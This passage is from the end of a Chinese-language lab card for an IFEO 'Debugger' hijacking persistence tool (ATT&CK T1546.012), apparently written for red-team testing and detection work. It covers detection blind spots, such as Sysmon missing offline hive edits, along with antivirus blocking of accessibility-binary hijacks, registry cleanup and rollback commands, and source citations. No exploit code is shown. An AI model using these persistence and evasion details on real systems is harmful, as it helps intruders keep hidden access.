- **注册表状态检查与盲区**：非实时排查可用 `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<HOST_EXE>" /s`（含 `Debugger`、`UseFilter`、`FilterFullPath`）或[冷门启动点命令卡](../../../../../知识库/检测响应/持久化与启动链/命令卡/Windows冷门启动点.md) 的 PowerShell 遍历；Sysmon 未配置 IFEO 路径时看不到写入，离线挂载 hive 修改也不会产生本机 Sysmon 事件。Vista 之后服务进程不按 IFEO `Debugger` 启动，检测服务类样本时应以用户态可执行程序为主，避免把服务启动失败误判为无持久化。
- **ASR/AV 与行为拦截**：对 `taskmgr.exe`、`sethc.exe`、`utilman.exe`、`logonui.exe` 等系统/辅助功能映像设置 `Debugger` 属于高风险持久化行为，实际环境会被 Defender 行为监控/启发式或组织配置的攻击面缩减（ASR）与注册表防护策略拦截（具体规则名、规则 ID 与默认启用状态随防病毒产品与策略版本而变，**写卡时未实机核对**）；本程序也在参数校验层拒绝这些映像名。若在靶场观察到拦截，应记录为防护生效证据，不应关闭防护继续测试。
- **ATT&CK 映射**：`T1546.012`（Event Triggered Execution: Image File Execution Options Injection，<https://attack.mitre.org/techniques/T1546.012/>），本卡已按 2026-12-23 公开页面核对编号与名称；库内检测映射见 [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 47 行“服务调试劫持”方向与 [Sysmon IFEO 规则](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_image_file_exec_options.xml)。具体规则名、阈值与告警分级**写卡时回填**；事件字段与采集配置另见 [Sysmon日志采集 README](../../../../../知识库/检测响应/Sysmon日志采集/README.md) 与 [Windows日志分析 README](../../../../../知识库/检测响应/Windows日志分析/README.md)。

## 清理与回滚

- 正常恢复：在管理员终端执行 `IFEO调试器劫持.exe --restore --host-exe <HOST_EXE> --debugger-exe <DEBUGGER_EXE> --backup-reg <BACKUP_REG>`（或从 `cskf.json` 读取同名配置）。备份文件存在时先 `reg import <BACKUP_REG>`，再删除 `Debugger`/`UseFilter`/`FilterFullPath`，子键为空时删除子键，最后回读确认 `Debugger` 不存在；日志应出现 `restore.import.ok`（或 `restore.no_backup`）、`restore.delete.ok` 或 `restore.delete.skipped`、`restore.verify.ok`。
- 手工等价命令（仅在自备隔离测试机核对，执行前确认目标为自备 `<HOST_EXE>`）：`reg delete "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<HOST_EXE>" /v Debugger /f`；若曾使用 `--use-filter`，再执行 `/v UseFilter /f` 与 `/v FilterFullPath /f`；然后 `reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<HOST_EXE>"` 确认无 `Debugger`（或子键已不存在）。备份文件存在时也可直接 `reg import <BACKUP_REG>`，但导入后仍需删除本工具新增的 `Debugger`/`UseFilter`/`FilterFullPath`（`reg import` 是合并而非替换）。
- `--apply` 中途失败：按上一条手工或 `--restore` 恢复，再复验 `Debugger` 不存在；若 `reg import` 报错，核对 `<BACKUP_REG>` 未被截断/删除，必要时从测试机快照回滚。恢复失败也不得留在半写入状态继续测试。
- 复验方法：`IFEO调试器劫持.exe --selftest ...` 应输出 `debugger_present=0`；`reg query` 无 `Debugger`；若应用前子键不存在，删除后 `image file execution options\<HOST_EXE>` 子键应不存在。测试自备调试器与宿主是否退出后，再删除自备程序（不属于本卡源码）与临时文件。
- 删除测试产物：删除备份文件 `<BACKUP_REG>`、临时 `cskf.json`、`stderr` 重定向日志、编译产生的 `IFEO调试器劫持.exe`/`.obj` 与测试截图/事件导出副本；核对仓库仅保留本卡 Markdown，无 `.reg`、二进制、日志或配置残留。
- 清理环境变量与事件采集：清除测试 shell 临时设置的 `CSKF_CONFIG`、`CSKF_HOST_EXE`、`CSKF_DEBUGGER_EXE`、`CSKF_BACKUP_REG`、`CSKF_LOG_LEVEL`（PowerShell `Remove-Item Env:CSKF_*`；Bash `unset CSKF_*`）；若为采集临时调整了 Sysmon 配置或启用注册表审计，按备份恢复原配置并删除自建采集副本，复验 `Get-ChildItem Env:CSKF_*` 为空、测试机快照状态与操作前一致。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)（卡头、代码单元、收尾四节与写入边界）、[写作规范](../../../../../项目文档/写作规范.md)（写法与详尽注释要求）。
- [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02：占位符、四层注入、JSON Lines 字段、退出码 0–4 与依赖基线）、[RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)（R-C2X-235 需求行与交付约定；本次按限制只写卡文件，未改 README 与交接表）。
- [Windows启动链全景检测映射](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/检测映射.md) 第 2.1 节（注册表遥测与“服务调试劫持”规则方向）、[Windows冷门启动点.md](../../../../../知识库/检测响应/持久化与启动链/命令卡/Windows冷门启动点.md)（IFEO `Debugger`/`GlobalFlag` 只读遍历）。
- [Sysmon IFEO 注册表规则 include_image_file_exec_options.xml](../../../../../知识库/检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_image_file_exec_options.xml)（`T1546.012`、`Image File Execution Options` 原生与 `Wow6432Node` 两条 `begin with` 规则）、[Sysmon日志采集 README](../../../../../知识库/检测响应/Sysmon日志采集/README.md)（事件字段与采集配置）、[Windows日志分析 README](../../../../../知识库/检测响应/Windows日志分析/README.md)。
- [debugging-a-service.md](../../../../../知识库/检测响应/持久化与启动链/Windows启动链全景/上游原文/MicrosoftDocs-win32/desktop-src/Services/debugging-a-service.md)（IFEO `Debugger` 位置、完整调试器路径要求与 Vista 起服务不再支持的说明）。

### 官方文档与上游出处（取得日期 2026-12-23）

| 标题 | 发布者 | 原始地址 | 版本 | 许可 |
| --- | --- | --- | --- | --- |
| Debugging a Service（MicrosoftDocs/win32 归档） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/services/debugging-a-service> | 库内归档 `desktop-src/Services/debugging-a-service.md`，`ms.date 05/31/2018` | 文档 CC BY 4.0 |
| Registry Functions（`RegCreateKeyExW`、`RegSetValueExW`、`RegQueryValueExW`、`RegDeleteValueW`、`RegDeleteKeyW`） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/winreg/> | 接口语义以官方页面为准 | 文档 CC BY 4.0 |
| Process and Thread Functions / Process Creation Flags（`CreateProcessW`、`CREATE_NO_WINDOW`） | Microsoft | <https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-createprocessw> | 接口语义以官方页面为准 | 文档 CC BY 4.0 |
| Registry command-line utility（`reg export` / `reg import` / `reg delete`） | Microsoft | <https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/reg> | Windows 10/11 自带版本 | 文档 CC BY 4.0 |
| MITRE ATT&CK：T1546.012 Event Triggered Execution: Image File Execution Options Injection | The MITRE Corporation | <https://attack.mitre.org/techniques/T1546.012/> | 页面版本以官方站点为准（2026-12-23 核对编号与名称） | CC BY-SA 4.0（编号与名称仅作出处标注） |
| Sysmon RegistryEvent include_image_file_exec_options.xml | olafhartong/modular-sysmon-config（库内归档） | <https://github.com/olafhartong/sysmon-modular> | 库内归档原文；规则 `technique_id=T1546.012` | 原仓库许可按其 LICENSE（库内归档仅作规则依据） |
| Windows SDK / MSVC 工具集下载与版本说明 | Microsoft | <https://learn.microsoft.com/en-us/windows/apps/windows-sdk/downloads> ；<https://visualstudio.microsoft.com/vs/> | Windows SDK 10.0.22621；MSVC 19.3x（按 D02 第 8 节基线，实际版本以卡内 `cl` 输出为准） | 官方文档与工具许可见对应页面 |

### 许可

本文与所附 C++17 源码为项目原创内容，采用 MIT 许可（项目补写）。文中引用的 Microsoft 产品名称、API 名称、事件编号、注册表路径、MITRE ATT&CK 编号与 URL 归各自发布方所有，仅作出处标注与事实核对；库内归档文档与规则遵守其原许可，不构成再授权。文中不包含真实域名、公网地址、令牌、凭据、密钥与真实恶意代码；示例路径、时间戳与日志均为虚构或隔离靶场占位值。`UseFilter`/`FilterFullPath` 语义与实测事件字段**写卡时未实机核对**，证据状态为 `文档核对`。

取得日期：2026-12-23。
